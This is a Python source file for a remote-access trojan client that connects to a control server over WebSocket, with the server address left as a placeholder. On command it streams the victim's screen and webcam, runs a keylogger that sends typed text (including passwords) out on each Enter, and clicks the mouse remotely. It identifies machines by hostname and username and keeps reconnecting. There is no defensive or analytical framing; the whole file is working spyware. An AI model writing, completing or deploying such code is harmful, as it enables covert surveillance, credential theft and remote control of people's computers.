import os
import sys
import time
import json
import base64
import socket
import asyncio
import threading
from io import BytesIO
import websockets

# Import capture libraries (handle exceptions gracefully)
try:
    import mss
except ImportError:
    mss = None

try:
    import cv2
except ImportError:
    cv2 = None

try:
    from pynput import keyboard
except ImportError:
    keyboard = None

try:
    import pyautogui
    pyautogui.FAILSAFE = False
except ImportError:
    pyautogui = None

# Hostname and Username to generate client ID
try:
    client_id = f"{socket.gethostname()}_{os.getlogin()}"
except Exception:
    client_id = f"target_{int(time.time())}"

# Connection URL
SERVER_URL = "wss://BURAYI DOLDUR/ws/client/" + client_id

# Streaming states
screen_streaming = False
webcam_streaming = False
keylogger_running = False

# Keylogger buffer
keystroke_buffer = []
keyboard_listener = None

# Threads reference
screen_thread = None
webcam_thread = None

async def send_to_server(websocket, payload):
    try:
        await websocket.send(json.dumps(payload))
    except Exception as e:
        print(f"[-] Error sending data: {e}")

# Screen Stream Loop
def screen_stream_loop(loop, websocket):
    global screen_streaming
    if not mss:
        print("[-] mss module not available")
        return
        
    with mss.mss() as sct:
        # Get primary monitor info
        monitor = sct.monitors[1]
        while screen_streaming:
            try:
                # Capture screen
                img = sct.grab(monitor)
                # Convert to PNG/JPEG in-memory using PIL
                from PIL import Image
                pil_img = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
                
                # Resize slightly for optimization (performance/bandwidth)
                pil_img.thumbnail((1024, 768))
                
                output = BytesIO()
                pil_img.save(output, format="JPEG", quality=60)
                frame_data = base64.b64encode(output.getvalue()).decode('utf-8')
                
                # Schedule WebSocket send in main event loop
                asyncio.run_coroutine_threadsafe(
                    send_to_server(websocket, {
                        "type": "screen_frame",
                        "image": frame_data
                    }),
                    loop
                )
                time.sleep(0.15) # Cap FPS to ~6-7 to preserve bandwidth
            except Exception as e:
                print(f"[-] Screen capture error: {e}")
                time.sleep(1)

# Webcam Stream Loop
def webcam_stream_loop(loop, websocket):
    global webcam_streaming
    if not cv2:
        print("[-] OpenCV not available")
        return
        
    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        print("[-] Webcam not found or busy")
        return

    while webcam_streaming:
        try:
            ret, frame = cap.read()
            if not ret:
                time.sleep(0.5)
                continue
                
            # Resize image to save bandwidth
            frame = cv2.resize(frame, (640, 480))
            _, buffer = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 50])
            frame_data = base64.b64encode(buffer).decode('utf-8')
            
            asyncio.run_coroutine_threadsafe(
                send_to_server(websocket, {
                    "type": "webcam_frame",
                    "image": frame_data
                }),
                loop
            )
            time.sleep(0.1)
        except Exception as e:
            print(f"[-] Webcam capture error: {e}")
            time.sleep(1)
            
    cap.release()

# Keylogger Callback
def on_press(key, loop, websocket):
    global keystroke_buffer
    if not keylogger_running:
        return False # Stop listener
        
    try:
        if key == keyboard.Key.enter:
            # When enter is pressed, send buffered keystrokes to the server and clear buffer
            if keystroke_buffer:
                keys_sent = "".join(keystroke_buffer)
                keystroke_buffer = []
                asyncio.run_coroutine_threadsafe(
                    send_to_server(websocket, {
                        "type": "keystrokes",
                        "keys": keys_sent
                    }),
                    loop
                )
        elif key == keyboard.Key.space:
            keystroke_buffer.append(" ")
        elif key == keyboard.Key.backspace:
            if keystroke_buffer:
                keystroke_buffer.pop()
        else:
            # Get printable character
            char = getattr(key, 'char', None)
            if char:
                keystroke_buffer.append(char)
    except Exception as e:
        print(f"[-] Keylogger error: {e}")

async def client_loop():
    global screen_streaming, webcam_streaming, keylogger_running, keyboard_listener, screen_thread, webcam_thread
    loop = asyncio.get_event_loop()
    
    print(f"[*] Attempting connection to {SERVER_URL}...")
    while True:
        try:
            async with websockets.connect(SERVER_URL) as websocket:
                print("[+] Connected to Control Panel!")
                
                while True:
                    message = await websocket.recv()
                    data = json.loads(message)
                    cmd_type = data.get("type")
                    
                    if cmd_type == "start_screen":
                        if not screen_streaming:
                            screen_streaming = True
                            screen_thread = threading.Thread(target=screen_stream_loop, args=(loop, websocket), daemon=True)
                            screen_thread.start()
                            print("[+] Started screen streaming")
                            
                    elif cmd_type == "stop_screen":
                        screen_streaming = False
                        print("[-] Stopped screen streaming")
                        
                    elif cmd_type == "start_webcam":
                        if not webcam_streaming:
                            webcam_streaming = True
                            webcam_thread = threading.Thread(target=webcam_stream_loop, args=(loop, websocket), daemon=True)
                            webcam_thread.start()
                            print("[+] Started webcam streaming")
                            
                    elif cmd_type == "stop_webcam":
                        webcam_streaming = False
                        print("[-] Stopped webcam streaming")
                        
                    elif cmd_type == "start_keylogger":
                        if not keylogger_running and keyboard:
                            keylogger_running = True
                            keyboard_listener = keyboard.Listener(on_press=lambda k: on_press(k, loop, websocket))
                            keyboard_listener.start()
                            print("[+] Keylogger started")
                            
                    elif cmd_type == "stop_keylogger":
                        keylogger_running = False
                        if keyboard_listener:
                            keyboard_listener.stop()
                        print("[-] Keylogger stopped")
                        
                    elif cmd_type == "mouse_click" and pyautogui:
                        # Scale screen percentage coordinates to client screen resolution
                        width, height = pyautogui.size()
                        x = int(data.get("x", 0) * width)
                        y = int(data.get("y", 0) * height)
                        button = data.get("button", "left")
                        
                        pyautogui.click(x, y, button=button)
                        print(f"[+] Executed remote mouse click: {button} click at ({x}, {y})")

        except (websockets.exceptions.ConnectionClosed, ConnectionRefusedError, socket.error) as e:
            print(f"[-] Connection failed/closed: {e}. Retrying in 5 seconds...")
            # Clean up streams
            screen_streaming = False
            webcam_streaming = False
            keylogger_running = False
            if keyboard_listener:
                keyboard_listener.stop()
            await asyncio.sleep(5)
        except Exception as e:
            print(f"[!] Unknown client loop exception: {e}")
            await asyncio.sleep(5)

if __name__ == "__main__":
    try:
        asyncio.run(client_loop())
    except KeyboardInterrupt:
        print("\n[-] Client terminated by user.")
